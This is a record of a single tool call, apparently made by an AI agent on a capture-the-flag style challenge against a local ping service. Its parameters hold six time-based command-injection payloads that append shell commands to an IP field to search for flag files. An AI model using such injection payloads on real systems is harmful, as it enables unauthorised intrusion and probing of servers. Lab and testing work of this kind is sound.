# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":7,"method":"POST","timeout":20,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; if find / -maxdepth 1 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if find /app -maxdepth 2 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if find /home -maxdepth 3 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if find /srv /opt /var/www /tmp -maxdepth 3 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if find /usr /etc -maxdepth 2 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if find / -maxdepth 2 -name 'flag*' -perm -004 \u003e/dev/null 2\u003e\u00261; then sleep 4; fi"]}},"identifier":"narrow_flag_dir"}
```

